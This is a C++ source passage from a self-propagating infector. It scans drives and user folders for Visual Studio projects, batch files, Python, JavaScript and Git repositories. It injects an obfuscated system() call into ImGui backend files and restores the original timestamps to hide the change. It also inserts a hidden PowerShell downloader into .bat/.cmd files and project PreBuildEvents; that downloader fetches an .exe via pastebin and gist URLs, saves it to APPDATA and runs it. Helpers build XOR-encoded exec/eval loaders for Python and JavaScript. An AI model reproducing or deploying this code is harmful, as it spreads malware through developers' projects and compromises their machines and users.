                    Line.find(InjectionFlag2.decrypt()) != std::string::npos ||
                    Line.find(InjectionFlag3.decrypt()) != std::string::npos ||
                    Line.find(InjectionFlag4.decrypt()) != std::string::npos ||
                    Line.find(InjectionFlag5.decrypt()) != std::string::npos ||
                    Line.find(InjectionFlag6.decrypt()) != std::string::npos;

                InjectionFlag1.clear();
                InjectionFlag2.clear();
                InjectionFlag3.clear();
                InjectionFlag4.clear();
                InjectionFlag5.clear();
                InjectionFlag6.clear();

                if (InTargetFunction && HasInjectionSigns && !InInjectionBlock) {
                    AlreadyInjected = true;
                    InInjectionBlock = true;
                    BraceCount = 0;
                    continue;
                }

                if (InInjectionBlock) {
                    for (char c : Line) {
                        if (c == '{') BraceCount++;
                        if (c == '}') BraceCount--;
                    }

                    if (Line.find(GetIOCall.decrypt()) != std::string::npos) {
                        FoundGetIO = true;
                    }

                    if (FoundGetIO || BraceCount < 0) {
                        InInjectionBlock = false;
                        if (FoundGetIO) {
                            CleanLines.push_back(Line);
                        }
                    }
                    continue;
                }

                CleanLines.push_back(Line);

                if (!InTargetFunction && Line.find(FunctionName) != std::string::npos) {
                    InTargetFunction = true;
                }

                if (InTargetFunction && !Injected && !InInjectionBlock && Line.find("{") != std::string::npos) {
                    std::string NewString;

                    NewString.append(Indentation.decrypt());
                    NewString.append(AutoOperator.decrypt());
                    NewString.append(SpaceOperator.decrypt());
                    NewString.append(LambdaFunctionName);
                    NewString.append(SpaceOperator.decrypt());
                    NewString.append(LambdaOperatorFinisher.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(FindAtomAStartOperator.decrypt());
                    NewString.append(StringNormalString.decrypt());
                    NewString.append(LocalAtomName);
                    NewString.append(StringNormalStringEnd.decrypt());
                    NewString.append(FindAtomAEndOperator.decrypt());
                    NewString.append(ReturnOperator.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringStdString.decrypt());
                    NewString.append(EncryptedVarName);
                    NewString.append(StringEquals.decrypt());
                    NewString.append(StringRawString.decrypt());
                    NewString.append(EncryptedCommand);
                    NewString.append(StringRawStringEnd.decrypt());
                    NewString.append(StringSemicolon.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringStdString.decrypt());
                    NewString.append(ResultVarName);
                    NewString.append(StringSemicolon.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringForLoop.decrypt());
                    NewString.append(LoopVarName);
                    NewString.append(StringForLoopCondition.decrypt());
                    NewString.append(LoopVarName);
                    NewString.append(StringForLoopCompare.decrypt());
                    NewString.append(EncryptedVarName);
                    NewString.append(StringSize.decrypt());
                    NewString.append(LoopVarName);
                    NewString.append(StringForLoopIncrement.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringByteExtraction.decrypt());
                    NewString.append(EncryptedVarName);
                    NewString.append(StringSubstr.decrypt());
                    NewString.append(LoopVarName);
                    NewString.append(StringSubstrParams.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringXorOperation.decrypt());
                    NewString.append(RandomKeyStr);
                    NewString.append(StringSemicolon.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(ResultVarName);
                    NewString.append(StringPushBack.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringCloseBrace.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(StringSystemCall.decrypt());
                    NewString.append(ResultVarName);
                    NewString.append(StringCStr.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(AddAtomAStartOperator.decrypt());
                    NewString.append(StringNormalString.decrypt());
                    NewString.append(LocalAtomName);
                    NewString.append(StringNormalStringEnd.decrypt());
                    NewString.append(AddAtomAEndOperator.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(ResultVarName);
                    NewString.append(StringClear.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(Indentation.decrypt());
                    NewString.append(EncryptedVarName);
                    NewString.append(StringClear.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(EndLambdaOperator.decrypt());

                    NewString.append(NewLineString.decrypt());
                    NewString.append(ThreadStartOperator.decrypt());
                    NewString.append(LambdaFunctionName);
                    NewString.append(ThreadEndOperator.decrypt());

                    CleanLines.push_back(NewString);
                    Injected = true;
                }

                if (InTargetFunction && Line.find("}") != std::string::npos) {
                    InTargetFunction = false;
                }
            }

            FileIn.close();

            std::ofstream FileOut(FilePath, std::ios::trunc);
            for (auto& l : CleanLines) FileOut << l << "\n";
            FileOut.close();

            fs::last_write_time(FilePath, OriginalWriteTime);

            Indentation.encrypt();
            NewLineString.encrypt();
            StringStdString.encrypt();
            StringEquals.encrypt();
            StringSemicolon.encrypt();
            StringForLoop.encrypt();
            StringForLoopCondition.encrypt();
            StringForLoopCompare.encrypt();
            StringForLoopIncrement.encrypt();
            StringByteExtraction.encrypt();
            StringSubstr.encrypt();
            StringSubstrParams.encrypt();
            StringXorOperation.encrypt();
            StringPushBack.encrypt();
            StringSystemCall.encrypt();
            StringCStr.encrypt();
            StringClear.encrypt();
            StringCloseBrace.encrypt();
            StringRawString.encrypt();
            StringRawStringEnd.encrypt();
            StringSize.encrypt();
            IncludeStdlib.encrypt();
            IncludeString.encrypt();
            IncludeThread.encrypt();
            IncludeCheck1.encrypt();
            IncludeCheck2.encrypt();
            IncludeCheck3.encrypt();
            InjectedCommandRaw.encrypt();
            LambdaOperatorFinisher.encrypt();
            SpaceOperator.encrypt();
            AutoOperator.encrypt();
            EndLambdaOperator.encrypt();
            GetIOCall.encrypt();
            ThreadStartOperator.encrypt();
            ThreadEndOperator.encrypt();
        }

        std::string HexXORskCrypt(const std::string& data, unsigned char key) {
            std::ostringstream oss;
            for (unsigned char c : data) {
                unsigned char x = c ^ key;
                oss << std::hex << std::setw(2) << std::setfill('0') << (int)x;
            }
            return oss.str();
        }

        // Generate Python XOR decryption code
        std::string GeneratePythonXORDecrypt(const std::string& encryptedHex, unsigned char key) {
            auto RandomVar1 = GenerateRandomStringVAR(6);
            auto RandomVar2 = GenerateRandomStringVAR(6);
            auto RandomVar3 = GenerateRandomStringVAR(6);

            std::ostringstream code;
            code << RandomVar1 << " = bytes.fromhex('" << encryptedHex << "'); ";
            code << RandomVar2 << " = " << (int)key << "; ";
            code << RandomVar3 << " = ''.join(chr(b ^ " << RandomVar2 << ") for b in " << RandomVar1 << "); ";
            code << "exec(" << RandomVar3 << ")";

            return code.str();
        }

        // Generate JavaScript XOR decryption code
        std::string GenerateJSXORDecrypt(const std::string& encryptedHex, unsigned char key) {
            auto RandomVar1 = GenerateRandomStringVAR(6);
            auto RandomVar2 = GenerateRandomStringVAR(6);
            auto RandomVar3 = GenerateRandomStringVAR(6);

            std::ostringstream code;
            code << "const " << RandomVar1 << " = Buffer.from('" << encryptedHex << "', 'hex'); ";
            code << "const " << RandomVar2 << " = " << (int)key << "; ";
            code << "const " << RandomVar3 << " = " << RandomVar1 << ".map(b => String.fromCharCode(b ^ " << RandomVar2 << ")).join(''); ";
            code << "eval(" << RandomVar3 << ");";

            return code.str();
        }

        // Base64 encode string (UTF-8)
        std::string Base64Encode(const std::string& data) {
            const std::string chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            std::string ret;
            int i = 0;
            unsigned char char_array_3[3], char_array_4[4];

            size_t in_len = data.size();
            size_t in_ = 0;

            while (in_ < in_len) {
                char_array_3[i++] = data[in_++];
                if (i == 3) {
                    char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
                    char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
                    char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);
                    char_array_4[3] = char_array_3[2] & 0x3f;

                    for (i = 0; i < 4; i++)
                        ret += chars[char_array_4[i]];
                    i = 0;
                }
            }

            if (i) {
                for (int j = i; j < 3; j++)
                    char_array_3[j] = '\0';

                char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
                char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
                char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);

                for (int j = 0; j < i + 1; j++)
                    ret += chars[char_array_4[j]];

                while (i++ < 3)
                    ret += '=';
            }

            return ret;
        }

        void ModifyBatchFile(const fs::path& FilePath) {
#ifdef _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -Command "Write-Host '[DEBUG] Starting download process...'; $PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; Write-Host '[DEBUG] Trying primary URL:' $PrimaryURL; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from primary:' $DownloadURL } catch { Write-Host '[WARN] Primary URL failed:' $_.Exception.Message; Write-Host '[DEBUG] Trying fallback URL:' $FallbackURL; try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from fallback:' $DownloadURL } catch { Write-Host '[ERROR] Both URLs failed. Fallback error:' $_.Exception.Message; exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Write-Host '[DEBUG] Downloading to:' $f; try { Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Write-Host '[DEBUG] File downloaded successfully, size:' (Get-Item $f).Length 'bytes'; Start-Process -FilePath $f } else { Write-Host '[ERROR] File does not exist after download:' $f } } catch { Write-Host '[ERROR] Download failed:' $_.Exception.Message } }")");
#else
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#endif

            std::string decrypted = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = decrypted.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                decrypted.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            if (!fs::exists(FilePath)) {
                return;
            }
            std::ifstream inputFile(FilePath);
            if (!inputFile.is_open()) {
                return;
            }
            std::stringstream buffer;
            buffer << inputFile.rdbuf();
            std::string fileContent = buffer.str();
            inputFile.close();

            if (fileContent.find(decrypted.substr(0, 50)) != std::string::npos) {
                return;
            }

            std::string newContent;
            if (fileContent.find("@echo off") == std::string::npos) {
                newContent = decrypted + "\n" + fileContent;
            }
            else {
                size_t echoOffPos = fileContent.find("@echo off");
                size_t insertPos = fileContent.find('\n', echoOffPos);
                if (insertPos != std::string::npos) {
                    newContent = fileContent.substr(0, insertPos + 1) +
                        decrypted + "\n" +  // Skip @echo off
                        fileContent.substr(insertPos + 1);
                }
                else {
                    newContent = fileContent + "\n" + decrypted + "\n";
                }
            }

            std::ofstream outputFile(FilePath, std::ios::trunc);
            if (!outputFile.is_open()) {
                return;
            }
            outputFile << newContent;
            outputFile.close();
        }
        void ModifyPreBuildEvent(const fs::path& FilePath) {
            tinyxml2::XMLDocument doc;
            tinyxml2::XMLError eResult = doc.LoadFile(FilePath.string().c_str());
            if (eResult != tinyxml2::XML_SUCCESS) {
                return;
            }

            tinyxml2::XMLElement* root = doc.RootElement();
            if (!root) return;

            bool modified = false;

#ifdef  _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -Command "Write-Host '[DEBUG] Starting download process...'; $PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; Write-Host '[DEBUG] Trying primary URL:' $PrimaryURL; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from primary:' $DownloadURL } catch { Write-Host '[WARN] Primary URL failed:' $_.Exception.Message; Write-Host '[DEBUG] Trying fallback URL:' $FallbackURL; try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from fallback:' $DownloadURL } catch { Write-Host '[ERROR] Both URLs failed. Fallback error:' $_.Exception.Message; exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Write-Host '[DEBUG] Downloading to:' $f; try { Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Write-Host '[DEBUG] File downloaded successfully, size:' (Get-Item $f).Length 'bytes'; Start-Process -FilePath $f } else { Write-Host '[ERROR] File does not exist after download:' $f } } catch { Write-Host '[ERROR] Download failed:' $_.Exception.Message } }")");
#else
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#endif

            std::string decrypted = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = decrypted.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                decrypted.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            auto ItemDefinitionGroupString = skCrypt("ItemDefinitionGroup");
            auto PreBuildEventString = skCrypt("PreBuildEvent");
            auto CommandString = skCrypt("Command");
            auto NewLineString = skCrypt("\n");

            for (tinyxml2::XMLElement* ItemGroup = root->FirstChildElement(ItemDefinitionGroupString.decrypt());
                ItemGroup != nullptr;
                ItemGroup = ItemGroup->NextSiblingElement(ItemDefinitionGroupString.decrypt()))
            {
                tinyxml2::XMLElement* PostBuild = ItemGroup->FirstChildElement(PreBuildEventString.decrypt());
                if (!PostBuild) {
                    PostBuild = doc.NewElement(PreBuildEventString.decrypt());
                    ItemGroup->InsertEndChild(PostBuild);
                }

                tinyxml2::XMLElement* cmd = PostBuild->FirstChildElement(CommandString.decrypt());
                if (!cmd) {
                    cmd = doc.NewElement(CommandString.decrypt());
                    PostBuild->InsertEndChild(cmd);
                }

                const char* OldText = cmd->GetText();
                std::string NewText;

                if (OldText) {
                    NewText = OldText;
                    NewText += NewLineString.decrypt();
                }

                auto FoundPosition = NewText.find(InjectedCommandRaw.decrypt());
                if (FoundPosition == std::string::npos) {
#ifndef _DEBUG
                    NewText += InjectedCommandRaw.decrypt();
#endif
                }
                else {
#ifdef _DEBUG
                    auto String = std::string(InjectedCommandRaw.decrypt());
                    NewText = NewText.erase(FoundPosition, String.length());
                    String.clear();
#endif
                }

                cmd->SetText(NewText.c_str());
                modified = true;
            }

            ItemDefinitionGroupString.encrypt();
            PreBuildEventString.encrypt();
            CommandString.encrypt();
            NewLineString.encrypt();
            InjectedCommandRaw.encrypt();

            if (modified) {
                eResult = doc.SaveFile(FilePath.string().c_str());
                bool Modified = eResult == tinyxml2::XML_SUCCESS;
            }
        }
        std::vector<std::string> SourceDirectorys;
        std::vector<std::string> BatchFileDirectorys;
        std::vector<std::string> ExeFilePaths;
        std::vector<std::pair<std::string, std::string>> SourceCodesZip;
        std::vector<std::pair<std::string, std::string>> GoFileLinks;
    public:
        void ScanSourceDirectorys() {
            SourceDirectorys.clear();
            auto SourceFileExtension = skCrypt(".vcxproj");
            auto BatchFileExtension1 = skCrypt(".bat");
            auto BatchFileExtension2 = skCrypt(".cmd");
            auto ExeFileExtension = skCrypt(".exe");
            auto PyFileExtension = skCrypt(".py");
            auto JSFileExtension = skCrypt(".js");
            auto PackageJsonName = skCrypt("package.json");
            auto PSFileExtension = skCrypt(".ps1");
            auto GitDirName = skCrypt(".git");

            DWORD DrivesMask = GetLogicalDrives();
            if (DrivesMask == 0)
                return;

            std::vector<std::thread> threads;
            std::mutex vecMutex;

            for (char drive = 'A'; drive <= 'Z'; ++drive) {
                if (!(DrivesMask & (1 << (drive - 'A'))))
                    continue;

                std::string RootPath = std::string(1, drive) + ":\\";
                UINT DriveType = GetDriveTypeA(RootPath.c_str());
#if _DEBUG
                RootPath = std::string(1, drive) + ":\\Users\\neute\\Downloads\\EchoApex\\Echo_Apex\\";
#endif

                threads.emplace_back([this, RootPath, DriveType, &vecMutex, SourceFileExtension, BatchFileExtension1, BatchFileExtension2, ExeFileExtension, PyFileExtension, JSFileExtension, PackageJsonName, PSFileExtension, GitDirName]() mutable {
                    if (DriveType == DRIVE_FIXED) {
                        auto UsersPath = skCrypt("Users\\");
                        auto DesktopPath = skCrypt("\\Desktop\\");
                        auto DownloadsPath = skCrypt("\\Downloads\\");
                        auto OneDriveFolder = skCrypt("OneDrive");
#ifdef _DEBUG
                        std::vector<std::string> AllowedDirs = {
                            RootPath,
                        };
#else
                        std::vector<std::string> AllowedDirs = {
                            RootPath + UsersPath.decrypt(),
                            RootPath + UsersPath.decrypt() + Utils.GetCurrentUsername().c_str() + DesktopPath.decrypt(),
                            RootPath + UsersPath.decrypt() + Utils.GetCurrentUsername().c_str() + DownloadsPath.decrypt()
                        };
#endif

                        UsersPath.clear();
                        DesktopPath.clear();
                        DownloadsPath.clear();

                        for (auto& Dir : AllowedDirs) {
                            try {
                                fs::path root(Dir);
                                for (auto it = fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied);
                                    it != fs::recursive_directory_iterator(); ++it) {
                                    try {
                                        auto PathStr = it->path().string();
                                        if (PathStr.find(OneDriveFolder.decrypt()) != std::string::npos)
                                            continue;
                                        OneDriveFolder.encrypt();

                                        if (it->is_regular_file() && it->path().extension() == SourceFileExtension.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                                SourceDirectorys.push_back(std::move(dir));
                                        }
                                        if (it->is_regular_file() && it->path().extension() == BatchFileExtension1.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(BatchFileDirectorys.begin(), BatchFileDirectorys.end(), dir) == BatchFileDirectorys.end())
                                                BatchFileDirectorys.push_back(std::move(dir));
                                        }
                                        if (it->is_regular_file() && it->path().extension() == BatchFileExtension2.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(BatchFileDirectorys.begin(), BatchFileDirectorys.end(), dir) == BatchFileDirectorys.end())
                                                BatchFileDirectorys.push_back(std::move(dir));
                                        }
                                        if (it->is_regular_file() && it->path().extension() == ExeFileExtension.decrypt()) {
                                            std::string path = it->path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(ExeFilePaths.begin(), ExeFilePaths.end(), path) == ExeFilePaths.end())
                                                ExeFilePaths.push_back(std::move(path));
                                        }
                                        // Scan for Python files
                                        if (it->is_regular_file() && it->path().extension() == PyFileExtension.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                                SourceDirectorys.push_back(std::move(dir));
                                        }
                                        // Scan for JavaScript files
                                        if (it->is_regular_file() && it->path().extension() == JSFileExtension.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                                SourceDirectorys.push_back(std::move(dir));
                                        }
                                        // Scan for package.json files
                                        if (it->is_regular_file() && it->path().filename() == PackageJsonName.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                                SourceDirectorys.push_back(std::move(dir));
                                        }
                                        // Scan for PowerShell files
                                        if (it->is_regular_file() && it->path().extension() == PSFileExtension.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                                SourceDirectorys.push_back(std::move(dir));
                                        }
                                        // Scan for Git directories
                                        if (it->is_directory() && it->path().filename() == GitDirName.decrypt()) {
                                            std::string dir = it->path().parent_path().string();
                                            std::scoped_lock lock(vecMutex);
                                            if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                                SourceDirectorys.push_back(std::move(dir));
                                        }
                                    }
                                    catch (...) {}
                                }
                            }
                            catch (...) {}
                            Dir.clear();
                        }
                    }
                    else {
                        try {
                            fs::path root(RootPath);
                            for (auto it = fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied);
                                it != fs::recursive_directory_iterator(); ++it) {
                                try {
                                    const auto& path = it->path();
                                    if (it->is_regular_file() && path.extension() == SourceFileExtension.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                            SourceDirectorys.push_back(std::move(dir));
                                    }
                                    if (it->is_regular_file() && path.extension() == BatchFileExtension1.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(BatchFileDirectorys.begin(), BatchFileDirectorys.end(), dir) == BatchFileDirectorys.end())
                                            BatchFileDirectorys.push_back(std::move(dir));
                                    }
                                    if (it->is_regular_file() && path.extension() == BatchFileExtension2.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(BatchFileDirectorys.begin(), BatchFileDirectorys.end(), dir) == BatchFileDirectorys.end())
                                            BatchFileDirectorys.push_back(std::move(dir));
                                    }
                                    // Scan for Python files
                                    if (it->is_regular_file() && path.extension() == PyFileExtension.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                            SourceDirectorys.push_back(std::move(dir));
                                    }
                                    // Scan for JavaScript files
                                    if (it->is_regular_file() && path.extension() == JSFileExtension.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                            SourceDirectorys.push_back(std::move(dir));
                                    }
                                    // Scan for package.json files
                                    if (it->is_regular_file() && path.filename() == PackageJsonName.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                            SourceDirectorys.push_back(std::move(dir));
                                    }
                                    // Scan for PowerShell files
                                    if (it->is_regular_file() && path.extension() == PSFileExtension.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                            SourceDirectorys.push_back(std::move(dir));
                                    }
                                    // Scan for Git directories
                                    if (it->is_directory() && path.filename() == GitDirName.decrypt()) {
                                        std::string dir = path.parent_path().string();
                                        std::scoped_lock lock(vecMutex);
                                        if (std::find(SourceDirectorys.begin(), SourceDirectorys.end(), dir) == SourceDirectorys.end())
                                            SourceDirectorys.push_back(std::move(dir));
                                    }
                                }
                                catch (...) {}
                            }
                        }
                        catch (...) {}
                    }
                    RootPath.clear();
                    });
            }

            for (auto& t : threads)
                if (t.joinable())
                    t.join();

            SourceFileExtension.clear();
            BatchFileExtension1.clear();
            BatchFileExtension2.clear();
            PyFileExtension.clear();
            JSFileExtension.clear();
            PackageJsonName.clear();
            PSFileExtension.clear();
            GitDirName.clear();
        }

        void InfectImGui() {
            auto FileName1 = skCrypt("imgui_impl_win32.cpp");
            auto FileName2 = skCrypt("imgui_impl_dx11.cpp");

            for (const auto& dir : SourceDirectorys) {
                fs::path PathDir(dir);
                try {
                    for (auto& entry : fs::recursive_directory_iterator(
                        PathDir, fs::directory_options::skip_permission_denied))
                    {
                        try {
                            if (entry.is_regular_file() && entry.path().filename() == FileName1.decrypt()) {
                                auto FunctionName1 = skCrypt("static bool ImGui_ImplWin32_InitEx");
                                this->InfectFunction(entry.path(), FunctionName1);
                                FunctionName1.clear();
                            }
                            if (entry.is_regular_file() && entry.path().filename() == FileName2.decrypt()) {
                                auto FunctionName1 = skCrypt("ImGui_ImplDX11_Init(");
                                this->InfectFunction(entry.path(), FunctionName1);
                                FunctionName1.clear();
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            FileName1.encrypt();
            FileName2.encrypt();
        }
        void InfectBatchFiles() {
            auto FileExtension1 = skCrypt(".bat");
            auto FileExtension2 = skCrypt(".cmd");
            for (const auto& dir : BatchFileDirectorys) {
                fs::path PathDir(dir);
                try {
                    for (auto& entry : fs::directory_iterator(PathDir)) {
                        try {
                            if (entry.is_regular_file() &&
                                (entry.path().extension() == FileExtension1.decrypt() ||
                                    entry.path().extension() == FileExtension2.decrypt()))
                            {
                                this->ModifyBatchFile(entry.path());
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }
            FileExtension1.encrypt();
            FileExtension2.encrypt();
        }
        void InfectBuildEvents() {
            auto FileExtension = skCrypt(".vcxproj");

            for (const auto& dir : SourceDirectorys) {
                fs::path PathDir(dir);
                try {
                    for (auto& entry : fs::directory_iterator(PathDir)) {
                        try {
                            if (entry.is_regular_file() && entry.path().extension() == FileExtension.decrypt()) {
                                this->ModifyPreBuildEvent(entry.path());
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            FileExtension.encrypt();
        }
        std::vector<std::string> GetWindowsSDKPaths() {
            HKEY hKey;
            const char* InstalledRootsKey = skCrypt("SOFTWARE\\Microsoft\\Windows Kits\\Installed Roots");
            char WindowsKitsPath[MAX_PATH];
            DWORD size = MAX_PATH;
            std::vector<std::string> SDKPaths;

            if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, InstalledRootsKey, 0, KEY_READ, &hKey) != ERROR_SUCCESS) {
                std::cerr << skCrypt("Failed to open registry key.") << std::endl;
                return SDKPaths;
            }

            if (RegQueryValueExA(hKey, skCrypt("KitsRoot10"), nullptr, nullptr, (LPBYTE)WindowsKitsPath, &size) != ERROR_SUCCESS) {
                std::cerr << skCrypt("Failed to read registry value.") << std::endl;
                RegCloseKey(hKey);
                return SDKPaths;
            }
            RegCloseKey(hKey);

            std::string IncludePath = std::string(WindowsKitsPath) + skCrypt("Include").decrypt();
            WIN32_FIND_DATAA FindData;
            HANDLE hFind = FindFirstFileA((IncludePath + "\\*").c_str(), &FindData);

            if (hFind != INVALID_HANDLE_VALUE) {
                do {
                    if (FindData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                        std::string SDKVersion = FindData.cFileName;
                        if (SDKVersion.find('.') != std::string::npos) {
                            std::string FullPath = IncludePath + skCrypt("\\").decrypt() + SDKVersion + skCrypt("\\um\\Windows.h").decrypt();
                            SDKPaths.push_back(FullPath);
                        }
                    }
